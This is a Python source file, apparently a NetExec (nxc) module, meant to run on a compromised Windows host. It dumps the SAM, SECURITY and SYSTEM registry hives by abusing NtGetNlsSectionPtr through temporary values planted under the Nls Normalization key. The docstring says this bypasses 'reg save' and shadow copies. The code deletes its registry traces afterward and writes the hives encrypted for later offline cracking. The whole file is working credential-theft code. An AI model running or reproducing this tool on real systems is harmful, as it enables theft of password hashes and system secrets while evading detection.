"""NLS hive dumper, executed ON THE TARGET by a Python 3.12 embeddable interpreter.

Maps the SAM, SECURITY and SYSTEM registry hives into memory through the NLS
normalization mechanism (NtGetNlsSectionPtr), bypassing "reg save" and shadow
copies, then writes an AES-256-GCM encrypted dump file and the key to a .key file.

Pure ctypes + struct so it runs on a stripped embeddable interpreter. Progress
goes to stderr. No stdout output is needed — nxc reads the key from the .key file.
"""

import ctypes
import os
import struct
import sys
from ctypes import wintypes

MAGIC = b"NLSDMP01"
VERSION = 1

# NLS section ids live in a private range to avoid clobbering real normalization forms.
NLS_ID_BASE = 0x50000000
# SectionType 12 works on Server 2016/2019/2022/2025; 10 and 14 are fallbacks.
SECTION_TYPES = (12, 10, 14)

# Registry hive layout: a 4096-byte base block (HBASE_BLOCK) followed by the hive bins.
HIVE_BASE_BLOCK_SIZE = 0x1000
# HBASE_BLOCK.Length: size of the hive bins after the base block.
HIVE_BINS_SIZE_OFFSET = 0x28

HIVES = (
    ("SAM", r"config\SAM"),
    ("SECURITY", r"config\SECURITY"),
    ("SYSTEM", r"config\SYSTEM"),
)

HKEY_LOCAL_MACHINE = 0x80000002
NLS_KEY = r"SYSTEM\CurrentControlSet\Control\Nls\Normalization"
KEY_QUERY_VALUE = 0x0001
KEY_SET_VALUE = 0x0002
REG_SZ = 1
ERROR_SUCCESS = 0
ERROR_FILE_NOT_FOUND = 2
TOKEN_QUERY = 0x0008
TokenElevation = 20
BCRYPT_USE_SYSTEM_PREFERRED_RNG = 2

ntdll = ctypes.windll.ntdll
advapi32 = ctypes.windll.advapi32
kernel32 = ctypes.windll.kernel32
bcrypt = ctypes.windll.bcrypt


def log(message):
    sys.stderr.write(f"[nls] {message}\n")
    sys.stderr.flush()


kernel32.GetCurrentProcess.restype = wintypes.HANDLE
kernel32.CloseHandle.argtypes = [wintypes.HANDLE]
kernel32.CloseHandle.restype = wintypes.BOOL

advapi32.OpenProcessToken.argtypes = [wintypes.HANDLE, wintypes.DWORD, ctypes.POINTER(wintypes.HANDLE)]
advapi32.OpenProcessToken.restype = wintypes.BOOL
advapi32.GetTokenInformation.argtypes = [wintypes.HANDLE, ctypes.c_int, ctypes.c_void_p, wintypes.DWORD, ctypes.POINTER(wintypes.DWORD)]
advapi32.GetTokenInformation.restype = wintypes.BOOL

advapi32.RegOpenKeyExW.argtypes = [wintypes.HKEY, wintypes.LPCWSTR, wintypes.DWORD, wintypes.DWORD, ctypes.POINTER(wintypes.HKEY)]
advapi32.RegOpenKeyExW.restype = wintypes.LONG
advapi32.RegQueryValueExW.argtypes = [wintypes.HKEY, wintypes.LPCWSTR, wintypes.LPDWORD, wintypes.LPDWORD, ctypes.c_void_p, wintypes.LPDWORD]
advapi32.RegQueryValueExW.restype = wintypes.LONG
advapi32.RegSetValueExW.argtypes = [wintypes.HKEY, wintypes.LPCWSTR, wintypes.DWORD, wintypes.DWORD, ctypes.c_void_p, wintypes.DWORD]
advapi32.RegSetValueExW.restype = wintypes.LONG
advapi32.RegDeleteValueW.argtypes = [wintypes.HKEY, wintypes.LPCWSTR]
advapi32.RegDeleteValueW.restype = wintypes.LONG
advapi32.RegCloseKey.argtypes = [wintypes.HKEY]
advapi32.RegCloseKey.restype = wintypes.LONG

bcrypt.BCryptOpenAlgorithmProvider.argtypes = [ctypes.POINTER(ctypes.c_void_p), wintypes.LPCWSTR, wintypes.LPCWSTR, wintypes.ULONG]
bcrypt.BCryptOpenAlgorithmProvider.restype = ctypes.c_long
bcrypt.BCryptSetProperty.argtypes = [ctypes.c_void_p, wintypes.LPCWSTR, ctypes.c_void_p, wintypes.ULONG, wintypes.ULONG]
bcrypt.BCryptSetProperty.restype = ctypes.c_long
bcrypt.BCryptGenerateSymmetricKey.argtypes = [ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p), ctypes.c_void_p, wintypes.ULONG, ctypes.c_void_p, wintypes.ULONG, wintypes.ULONG]
bcrypt.BCryptGenerateSymmetricKey.restype = ctypes.c_long
bcrypt.BCryptEncrypt.argtypes = [ctypes.c_void_p, ctypes.c_void_p, wintypes.ULONG, ctypes.c_void_p, ctypes.c_void_p, wintypes.ULONG, ctypes.c_void_p, wintypes.ULONG, ctypes.POINTER(wintypes.ULONG), wintypes.ULONG]
bcrypt.BCryptEncrypt.restype = ctypes.c_long
bcrypt.BCryptGenRandom.argtypes = [ctypes.c_void_p, ctypes.c_void_p, wintypes.ULONG, wintypes.ULONG]
bcrypt.BCryptGenRandom.restype = ctypes.c_long
bcrypt.BCryptDestroyKey.argtypes = [ctypes.c_void_p]
bcrypt.BCryptDestroyKey.restype = ctypes.c_long
bcrypt.BCryptCloseAlgorithmProvider.argtypes = [ctypes.c_void_p, wintypes.ULONG]
bcrypt.BCryptCloseAlgorithmProvider.restype = ctypes.c_long

NtGetNlsSectionPtr = ntdll.NtGetNlsSectionPtr
NtGetNlsSectionPtr.restype = ctypes.c_long  # NTSTATUS
NtGetNlsSectionPtr.argtypes = [
    ctypes.c_ulong,                   # SectionType
    ctypes.c_ulong,                   # SectionData (the NLS id)
    ctypes.c_void_p,                  # ContextData (NULL)
    ctypes.POINTER(ctypes.c_void_p),  # SectionPointer
    ctypes.POINTER(ctypes.c_ulong),   # SectionSize
]

NtUnmapViewOfSection = ntdll.NtUnmapViewOfSection
NtUnmapViewOfSection.restype = ctypes.c_long  # NTSTATUS
NtUnmapViewOfSection.argtypes = [wintypes.HANDLE, ctypes.c_void_p]


class BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO(ctypes.Structure):
    _fields_ = [
        ("cbSize", ctypes.c_ulong),
        ("dwInfoVersion", ctypes.c_ulong),
        ("pbNonce", ctypes.c_void_p),
        ("cbNonce", ctypes.c_ulong),
        ("pbAuthData", ctypes.c_void_p),
        ("cbAuthData", ctypes.c_ulong),
        ("pbTag", ctypes.c_void_p),
        ("cbTag", ctypes.c_ulong),
        ("pbMacContext", ctypes.c_void_p),
        ("cbMacContext", ctypes.c_ulong),
        ("cbAAD", ctypes.c_ulong),
        ("cbData", ctypes.c_ulonglong),
        ("dwFlags", ctypes.c_ulong),
    ]


def is_elevated():
    token = wintypes.HANDLE()
    if not advapi32.OpenProcessToken(kernel32.GetCurrentProcess(), TOKEN_QUERY, ctypes.byref(token)):
        return False
    try:
        elevation = wintypes.DWORD()
        returned = wintypes.DWORD()
        ok = advapi32.GetTokenInformation(token, TokenElevation, ctypes.byref(elevation), ctypes.sizeof(elevation), ctypes.byref(returned))
        return bool(ok) and elevation.value != 0
    finally:
        kernel32.CloseHandle(token)


def open_nls_key(access):
    handle = wintypes.HKEY()
    status = advapi32.RegOpenKeyExW(wintypes.HKEY(HKEY_LOCAL_MACHINE), NLS_KEY, 0, access, ctypes.byref(handle))
    if status != ERROR_SUCCESS:
        raise OSError(f"RegOpenKeyExW failed on {NLS_KEY}: {status}")
    return handle


def value_name_free(handle, name):
    size = wintypes.DWORD(0)
    status = advapi32.RegQueryValueExW(handle, name, None, None, None, ctypes.byref(size))
    return status == ERROR_FILE_NOT_FOUND


def pick_nls_id(handle):
    for _ in range(64):
        candidate = NLS_ID_BASE + struct.unpack("<I", os.urandom(4))[0] % 0x0FFFFFFF
        name = f"{candidate:08x}"
        if value_name_free(handle, name):
            return candidate, name
    raise OSError("Could not find a free NLS id after 64 attempts")


def set_nls_value(handle, name, hive_path):
    data = (hive_path + "\x00").encode("utf-16-le")
    status = advapi32.RegSetValueExW(handle, name, 0, REG_SZ, data, len(data))
    if status != ERROR_SUCCESS:
        raise OSError(f"RegSetValueExW failed for {name}: {status}")


def delete_nls_value(handle, name):
    status = advapi32.RegDeleteValueW(handle, name)
    if status != ERROR_SUCCESS:
        log(f"warning: could not delete NLS value {name}: {status}")


def map_hive(nls_id):
    for section_type in SECTION_TYPES:
        pointer = ctypes.c_void_p()
        size = ctypes.c_ulong()
        status = NtGetNlsSectionPtr(section_type, nls_id, None, ctypes.byref(pointer), ctypes.byref(size))
        if status != 0 or not pointer.value or size.value < HIVE_BASE_BLOCK_SIZE:
            log(f"NtGetNlsSectionPtr(type={section_type}) status=0x{status & 0xFFFFFFFF:08x} size={size.value}")
            continue
        try:
            # Read only the base block first: a bogus non-hive section can report a multi-GB size, and copying that before the magic check faults gigabytes resident.
            header = ctypes.string_at(pointer.value, HIVE_BASE_BLOCK_SIZE)
            if header[:4] != b"regf":
                log(f"section type {section_type} mapped {size.value} bytes but magic is not regf")
                continue
            hive_bins_size = struct.unpack_from("<I", header, HIVE_BINS_SIZE_OFFSET)[0]
            hive_size = min(HIVE_BASE_BLOCK_SIZE + hive_bins_size, size.value)
            return ctypes.string_at(pointer.value, hive_size)
        finally:
            NtUnmapViewOfSection(kernel32.GetCurrentProcess(), pointer)
    return None


def gen_random(size):
    buffer = (ctypes.c_ubyte * size)()
    status = bcrypt.BCryptGenRandom(None, buffer, size, BCRYPT_USE_SYSTEM_PREFERRED_RNG)
    if status != 0:
        raise OSError(f"BCryptGenRandom failed: 0x{status & 0xFFFFFFFF:08x}")
    return bytes(buffer)


def open_aes_gcm_provider():
    alg_handle = ctypes.c_void_p()
    status = bcrypt.BCryptOpenAlgorithmProvider(ctypes.byref(alg_handle), "AES", None, 0)
    if status != 0:
        raise OSError(f"BCryptOpenAlgorithmProvider failed: 0x{status & 0xFFFFFFFF:08x}")
    chaining_mode = "ChainingModeGCM\x00".encode("utf-16-le")
    status = bcrypt.BCryptSetProperty(alg_handle, "ChainingMode", chaining_mode, len(chaining_mode), 0)
    if status != 0:
        bcrypt.BCryptCloseAlgorithmProvider(alg_handle, 0)
        raise OSError(f"BCryptSetProperty(ChainingMode) failed: 0x{status & 0xFFFFFFFF:08x}")
    return alg_handle


def create_symmetric_key(alg_handle, key):
    key_handle = ctypes.c_void_p()
    key_buffer = (ctypes.c_ubyte * len(key)).from_buffer_copy(key)
    status = bcrypt.BCryptGenerateSymmetricKey(alg_handle, ctypes.byref(key_handle), None, 0, key_buffer, len(key), 0)
    if status != 0:
        raise OSError(f"BCryptGenerateSymmetricKey failed: 0x{status & 0xFFFFFFFF:08x}")
    return key_handle


def aes_gcm_encrypt(key_handle, nonce, plaintext, aad):
    nonce_buffer = (ctypes.c_ubyte * len(nonce)).from_buffer_copy(nonce)
    aad_buffer = (ctypes.c_ubyte * len(aad)).from_buffer_copy(aad)
    tag = (ctypes.c_ubyte * 16)()

    auth_info = BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO()
    auth_info.cbSize = ctypes.sizeof(BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO)
    auth_info.dwInfoVersion = 1
    auth_info.pbNonce = ctypes.cast(nonce_buffer, ctypes.c_void_p)
    auth_info.cbNonce = len(nonce)
    auth_info.pbAuthData = ctypes.cast(aad_buffer, ctypes.c_void_p)
    auth_info.cbAuthData = len(aad)
    auth_info.pbTag = ctypes.cast(tag, ctypes.c_void_p)
    auth_info.cbTag = len(tag)

    plaintext_buffer = (ctypes.c_ubyte * len(plaintext)).from_buffer_copy(plaintext)
    ciphertext = (ctypes.c_ubyte * len(plaintext))()
    out_len = wintypes.ULONG(0)
    status = bcrypt.BCryptEncrypt(key_handle, plaintext_buffer, len(plaintext), ctypes.byref(auth_info), None, 0, ciphertext, len(plaintext), ctypes.byref(out_len), 0)
    if status != 0:
        raise OSError(f"BCryptEncrypt failed: 0x{status & 0xFFFFFFFF:08x}")
    return bytes(ciphertext[:out_len.value]), bytes(tag)


def build_aad(name_bytes, original_size):
    return name_bytes + struct.pack("<I", original_size)


def collect_hives():
    """Map every hive, cleaning up each registry value right after it is mapped."""
    handle = open_nls_key(KEY_QUERY_VALUE | KEY_SET_VALUE)
    collected = []
    try:
        for name, hive_path in HIVES:
            nls_id, value_name = pick_nls_id(handle)
            set_nls_value(handle, value_name, hive_path)
            try:
                data = map_hive(nls_id)
            finally:
                delete_nls_value(handle, value_name)
            if data is None:
                log(f"failed to map {name} hive")
                continue
            log(f"mapped {name} hive ({len(data)} bytes)")
            collected.append((name, data))
    finally:
        advapi32.RegCloseKey(handle)
    return collected


def write_dump(output_path, key, hives):
    alg_handle = open_aes_gcm_provider()
    try:
        key_handle = create_symmetric_key(alg_handle, key)
        try:
            blobs = []
            for name, data in hives:
                name_bytes = name.encode("ascii").ljust(16, b"\x00")
                nonce = gen_random(12)
                ciphertext, tag = aes_gcm_encrypt(key_handle, nonce, data, build_aad(name_bytes, len(data)))
                header = name_bytes + struct.pack("<II", len(data), len(ciphertext)) + nonce + tag
                blobs.append(header + ciphertext)
        finally:
            bcrypt.BCryptDestroyKey(key_handle)
    finally:
        bcrypt.BCryptCloseAlgorithmProvider(alg_handle, 0)

    with open(output_path, "wb") as output:
        output.write(MAGIC + struct.pack("<III", VERSION, len(hives), 0))
        for blob in blobs:
            output.write(blob)


def main():
    output_path = sys.argv[1] if len(sys.argv) > 1 else os.path.join(os.path.dirname(os.path.abspath(sys.argv[0])), "dump.enc")
    if not is_elevated():
        log("process is not elevated, SAM/SECURITY/SYSTEM are not readable")
        return 1

    hives = collect_hives()
    if not hives:
        log("no hive could be mapped")
        return 1

    key = gen_random(32)
    write_dump(output_path, key, hives)
    key_path = output_path + ".key"
    with open(key_path, "w") as key_file:
        key_file.write(key.hex())
    log(f"wrote {len(hives)} encrypted hives to {output_path}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
